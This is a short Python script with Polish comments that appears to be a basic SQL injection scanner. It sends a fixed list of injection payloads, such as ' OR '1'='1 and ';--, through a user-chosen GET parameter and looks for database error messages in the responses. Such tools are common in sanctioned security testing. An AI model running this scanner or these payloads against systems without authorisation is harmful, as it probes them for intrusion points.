####
import requests

def test_sql_injection(url, param):
    # Payload, który często powoduje błąd SQL lub zmienia odpowiedź
    payloads = ["'", "\"", "' OR '1'='1", "\" OR \"1\"=\"1", "';--", "\";--"]

    vulnerable = False

    for payload in payloads:
        # Tworzymy URL z payloadem w parametrze
        test_url = f"{url}?{param}={payload}"
        print(f"Testowanie: {test_url}")
        response = requests.get(test_url)

        # Prosty check na podstawie typowych błędów SQL w treści strony
        errors = [
            "You have an error in your SQL syntax",
            "Warning: mysql_fetch_array()",
            "Unclosed quotation mark after the character string",
            "quoted string not properly terminated"
        ]

        for error in errors:
            if error.lower() in response.text.lower():
                print(f"[!] Możliwa podatność SQL Injection przy payloadzie: {payload}")
                vulnerable = True
                break

    if not vulnerable:
        print("[-] Nie wykryto podatności na podstawie testowanych payloadów.")


if __name__ == "__main__":
    target_url = input("Podaj URL (bez parametrów), np. http://example.com/page.php: ").strip()
    param_name = input("Podaj nazwę parametru GET do testowania, np. id: ").strip()

    test_sql_injection(target_url, param_name)


